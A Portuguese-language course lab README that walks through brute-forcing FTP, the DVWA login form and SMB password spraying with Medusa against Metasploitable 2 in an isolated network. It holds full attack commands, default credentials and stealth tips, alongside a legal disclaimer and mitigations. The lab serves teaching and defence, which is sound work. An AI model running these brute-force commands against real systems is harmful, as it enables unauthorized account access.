# 🛡️ Laboratório de Ataques de Força Bruta com Kali Linux e Medusa

Projeto prático desenvolvido para o desafio de código da DIO, com o objetivo de simular ataques de força bruta em serviços comuns (FTP, formulário web e SMB) utilizando o **Kali Linux** e a ferramenta **Medusa**, em um ambiente totalmente controlado e isolado.

---

## 📌 Sobre o projeto

Este repositório documenta um laboratório de testes de segurança ofensiva, no qual foram simulados três cenários de ataque:

1. Força bruta em serviço **FTP** (Metasploitable 2);
2. Automação de tentativas de login em **formulário web** (DVWA);
3. **Enumeração SMB** seguida de **password spraying**.

Para cada cenário, são apresentados: o comando utilizado, a wordlist correspondente, a validação do resultado e as recomendações de mitigação.

---

## ⚠️ Aviso Legal e Ético

> Todos os testes descritos aqui foram executados **exclusivamente em máquinas virtuais vulneráveis criadas para fins educacionais** (Metasploitable 2 e DVWA), em uma **rede interna isolada (host-only)**, sem qualquer conexão com a internet ou com sistemas de terceiros.
>
> Técnicas de força bruta e password spraying **só devem ser aplicadas em ambientes de laboratório próprios ou com autorização formal e explícita** do responsável pelo sistema. Utilizar essas técnicas contra sistemas reais sem autorização é crime, previsto no Brasil pela Lei nº 12.737/2012 (Lei Carolina Dieckmann) e pelo Marco Civil da Internet.

---

## 🧰 Ferramentas e Ambiente

| Componente | Função |
|---|---|
| **VirtualBox** | Virtualização das máquinas do laboratório |
| **Kali Linux** | Máquina atacante (ferramentas de pentest) |
| **Metasploitable 2** | Máquina alvo vulnerável (FTP, SMB, DVWA embarcado) |
| **Medusa** | Ferramenta de força bruta multi-protocolo |
| **Nmap** | Varredura e identificação de portas/serviços |
| **smbclient / enum4linux** | Enumeração e validação de acesso SMB |
| **curl** | Captura de cookies de sessão para o ataque web |

---

## 🏗️ Topologia do Laboratório

```
┌────────────────────┐        Rede Interna        ┌───────────────────────┐
│     Kali Linux      │ ◄────── (Host-Only) ─────► │   Metasploitable 2    │
│   (Atacante)         │        ex: 192.168.56.0/24 │ (Alvo - FTP/SMB/DVWA) │
│  192.168.56.10       │                            │   192.168.56.20       │
└────────────────────┘                             └───────────────────────┘
```

### Configuração da rede (VirtualBox)

1. Criar uma rede **Host-Only** em `Arquivo > Gerenciador de Rede Host-Only`.
2. Em ambas as VMs (Kali e Metasploitable 2), adicionar um adaptador de rede no modo **Host-Only Adapter**, usando a mesma rede criada.
3. Confirmar os IPs atribuídos com `ip a` (Kali) e `ifconfig` (Metasploitable 2).
4. Testar a conectividade:

```bash
ping -c 4 <IP_DO_METASPLOITABLE>
```

### Varredura inicial com Nmap

```bash
nmap -sV -p- 192.168.56.20
```

Serviços relevantes identificados: `21/tcp (FTP)`, `139,445/tcp (SMB)`, `80/tcp (HTTP - inclui o DVWA em /dvwa)`.

---

## 🎯 Cenário 1 — Força Bruta em FTP

O Metasploitable 2 expõe um serviço FTP (vsftpd) com credenciais fracas por padrão.

**Wordlists:** [`wordlists/usuarios.txt`](wordlists/usuarios.txt) e [`wordlists/senhas.txt`](wordlists/senhas.txt)

**Comando:**

```bash
medusa -h 192.168.56.20 -U wordlists/usuarios.txt -P wordlists/senhas.txt -M ftp -t 4
```

| Parâmetro | Significado |
|---|---|
| `-h` | IP do alvo |
| `-U` / `-P` | Arquivo de usuários / senhas |
| `-M ftp` | Módulo de ataque (FTP) |
| `-t 4` | Número de threads simultâneas |

**Resultado esperado:** combinação válida `msfadmin:msfadmin` (credencial padrão e publicamente documentada do Metasploitable 2).

**Validação manual:**

```bash
ftp 192.168.56.20
# usuário: msfadmin / senha: msfadmin
```

Script pronto: [`scripts/ftp_bruteforce.sh`](scripts/ftp_bruteforce.sh)

---

## 🎯 Cenário 2 — Força Bruta em Formulário Web (DVWA)

O DVWA (Damn Vulnerable Web Application), embarcado no Metasploitable 2, possui uma tela de login vulnerável a automação de tentativas.

> **Observação importante (limitação do Medusa):** nos níveis de segurança "medium" e "high" do DVWA, o formulário passa a exigir um token anti-CSRF renovado a cada submissão, o que dificulta ataques automatizados com o módulo `web-form` do Medusa. Por isso, este teste foi realizado com o **nível de segurança "low"**, no qual o token não é exigido — ponto reforçado na aula extra do curso sobre limitações da ferramenta.

**Passo 1 — Capturar o cookie de sessão:**

```bash
curl -s -c - http://192.168.56.20/dvwa/login.php | grep PHPSESSID
```

**Passo 2 — Executar o ataque:**

```bash
medusa -h 192.168.56.20 -u admin -P wordlists/senhas.txt \
  -M web-form \
  -m FORM:"/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed" \
  -m COOKIE:"security=low; PHPSESSID=<valor_capturado>"
```

**Resultado esperado:** combinação válida `admin:password` (credencial padrão do DVWA).

**Validação manual:** login via navegador em `http://192.168.56.20/dvwa/login.php` com a credencial encontrada.

Script pronto: [`scripts/dvwa_bruteforce.sh`](scripts/dvwa_bruteforce.sh)

---

## 🎯 Cenário 3 — Ataque em Cadeia: Enumeração SMB + Password Spraying

Diferente da força bruta tradicional (muitas senhas em um usuário), o **password spraying** testa **poucas senhas contra muitos usuários**, reduzindo o risco de bloqueio de conta — simulando um cenário corporativo mal configurado.

**Passo 1 — Enumeração de usuários e compartilhamentos:**

```bash
smbclient -L //192.168.56.20 -N
enum4linux -a 192.168.56.20
```

Lista de usuários construída a partir da enumeração: [`wordlists/usuarios_smb.txt`](wordlists/usuarios_smb.txt)

**Passo 2 — Password spraying (uma senha comum contra todos os usuários):**

```bash
medusa -h 192.168.56.20 -U wordlists/usuarios_smb.txt -p "123456" -M smbnt -t 1
```

> `-t 1` (thread única) é usado deliberadamente para simular um ataque "discreto", reduzindo a geração de ruído/lockouts — prática comum de password spraying real.

**Validação manual de acesso:**

```bash
smbclient //192.168.56.20/tmp -U msfadmin%msfadmin
```

Script pronto: [`scripts/smb_spray.sh`](scripts/smb_spray.sh)

---

## 📊 Resultados Obtidos (exemplo)

> Substitua esta tabela pelos resultados reais observados no seu laboratório, incluindo capturas de tela na pasta `/images`.

| Cenário | Serviço | Usuário | Senha | Resultado |
|---|---|---|---|---|
| 1 | FTP | msfadmin | msfadmin | ✅ Sucesso |
| 2 | DVWA (HTTP) | admin | password | ✅ Sucesso |
| 3 | SMB | msfadmin | 123456 | ❌ Falha |
| 3 | SMB | msfadmin | msfadmin | ✅ Sucesso (teste de validação manual) |

---

## 🛡️ Recomendações de Mitigação

- **Política de senhas fortes**: exigir complexidade mínima e proibir senhas padrão/óbvias (ex.: `msfadmin`, `admin`, `123456`).
- **Bloqueio de conta (account lockout)** após N tentativas falhas, com atraso progressivo (throttling).
- **Autenticação multifator (MFA)**, especialmente em serviços administrativos e expostos.
- **Rate limiting e fail2ban/WAF** para detectar e bloquear automaticamente IPs com múltiplas tentativas falhas.
- **Desabilitar serviços e protocolos desnecessários** (ex.: FTP anônimo, SMBv1, contas de exemplo).
- **Monitoramento e alertas (SIEM/logs)** para padrões de autenticação anômalos (muitas tentativas em curto intervalo, de um mesmo IP ou contra múltiplos usuários).
- **Segmentação de rede** e uso de VPN/jump host para acesso a serviços administrativos internos.
- **Assinatura SMB obrigatória** e restrição de sessões nulas/anônimas.
- **Tokens anti-CSRF e CAPTCHA** em formulários de login web, dificultando automação.
- **Troca de credenciais padrão** antes de qualquer implantação em produção.

---

## 📚 Lições Aprendidas

Este laboratório reforçou, na prática, como **credenciais padrão e políticas de senha fracas** continuam sendo uma das principais portas de entrada em ambientes reais, mesmo décadas após essas vulnerabilidades serem amplamente conhecidas. Também ficou evidente que:

- Ferramentas como o Medusa são eficazes para auditorias rápidas, mas possuem limitações (ex.: lidar com tokens CSRF dinâmicos em aplicações web), exigindo conhecimento complementar (scripts, Burp Suite, Hydra, etc.).
- O **password spraying** é uma técnica mais furtiva que a força bruta tradicional e, por isso, exige defesas específicas (monitoramento por padrão de usuários, não apenas por volume de tentativas em uma única conta).
- Documentar cada etapa (comandos, evidências, resultados) é essencial tanto para fins de auditoria quanto para a construção de um portfólio técnico confiável.

---

## 🗂️ Estrutura do Repositório

```
.
├── README.md
├── wordlists/
│   ├── usuarios.txt
│   ├── senhas.txt
│   └── usuarios_smb.txt
├── scripts/
│   ├── ftp_bruteforce.sh
│   ├── dvwa_bruteforce.sh
│   └── smb_spray.sh
└── images/
    └── (capturas de tela do laboratório)
```

---

## 📎 Referências

- [Kali Linux – Site Oficial](https://www.kali.org/)
- [DVWA – Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [Medusa – Documentação](http://foofus.net/goons/jmk/medusa/medusa.html)
- [Nmap – Manual Oficial](https://nmap.org/book/man.html)
- [Metasploitable 2 – Rapid7](https://docs.rapid7.com/metasploit/metasploitable-2/)

---

**Autor:** _[seu nome aqui]_
**Curso:** Formação em Segurança Ofensiva — DIO
